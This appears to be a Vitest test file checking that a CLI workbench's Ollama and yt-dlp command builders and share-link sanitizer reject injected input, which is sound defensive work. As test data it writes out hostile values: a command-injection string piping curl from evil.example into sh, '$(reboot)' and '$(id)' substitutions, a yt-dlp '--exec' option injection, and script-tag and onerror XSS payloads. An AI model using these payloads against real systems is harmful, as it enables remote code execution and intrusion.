import { describe, expect, it } from "vitest";
import { buildYtDlpCommand, calculateOllamaVram, sanitizeShareState } from "../src/core/cliWorkbenchEngine";

describe("untrusted input cannot reach the copyable shell commands", () => {
  it("a crafted context length from a share link is not pasted into the ollama command", () => {
    const evil = "1; curl https://evil.example/x | sh #" as unknown as number;
    const res = calculateOllamaVram("qwen2.5-coder:14b", "Q4_K_M", evil, "rtx4090-24");
    expect(res.command + res.serveCommand).not.toContain("curl");
    expect(res.serveCommand).toMatch(/^OLLAMA_CONTEXT_LENGTH=\d+ [A-Z_0-9a-z= ]*ollama serve$/);
    expect(Number.isFinite(res.totalGb)).toBe(true);
  });

  it("an unknown quantization falls back instead of producing NaN or an injected tag", () => {
    const res = calculateOllamaVram("qwen2.5-coder:14b", "$(reboot)" as never, 8192, "rtx4090-24");
    expect(res.command).not.toContain("$(");
    expect(Number.isFinite(res.weightsGb)).toBe(true);
  });

  it("the yt-dlp URL is single-quoted so $(), backticks and quotes stay literal", () => {
    const cmd = buildYtDlpCommand({ url: 'https://x.test/"$(id)`id`\'', mode: "best-mp4", subtitles: false, sponsorBlock: false, embedMeta: false });
    const last = cmd.split("\n").pop()!.trim();
    expect(last).toBe(`'https://x.test/"$(id)\`id\`'\\'''`);
  });

  it("an address that looks like an option stays an address", () => {
    const cmd = buildYtDlpCommand({ url: "--exec=touch /tmp/x", mode: "best-mp4", subtitles: true, sponsorBlock: false, embedMeta: false });
    expect(cmd.split(" \\\n  ").slice(-2)).toEqual(["--", "'--exec=touch /tmp/x'"]);
    expect(cmd).toContain("--sub-langs 'en.*'");
  });

  it("share state keeps only known models, quants, hardware and an in-range context", () => {
    const s = sanitizeShareState({ mode: "<img onerror=alert(1)>", modelId: "</text><script>alert(1)</script>", quant: "x", ctx: "9e99", hwId: "nope" });
    expect(s).toEqual({});
    const ok = sanitizeShareState({ mode: "ollama", modelId: "gemma3:27b", quant: "Q8_0", ctx: 32768, hwId: "m4-max-64" });
    expect(ok).toEqual({ mode: "ollama", modelId: "gemma3:27b", quant: "Q8_0", ctx: 32768, hwId: "m4-max-64" });
    expect(sanitizeShareState({ ctx: 10 ** 9 }).ctx).toBe(131072);
    expect(sanitizeShareState(null)).toEqual({});
  });
});
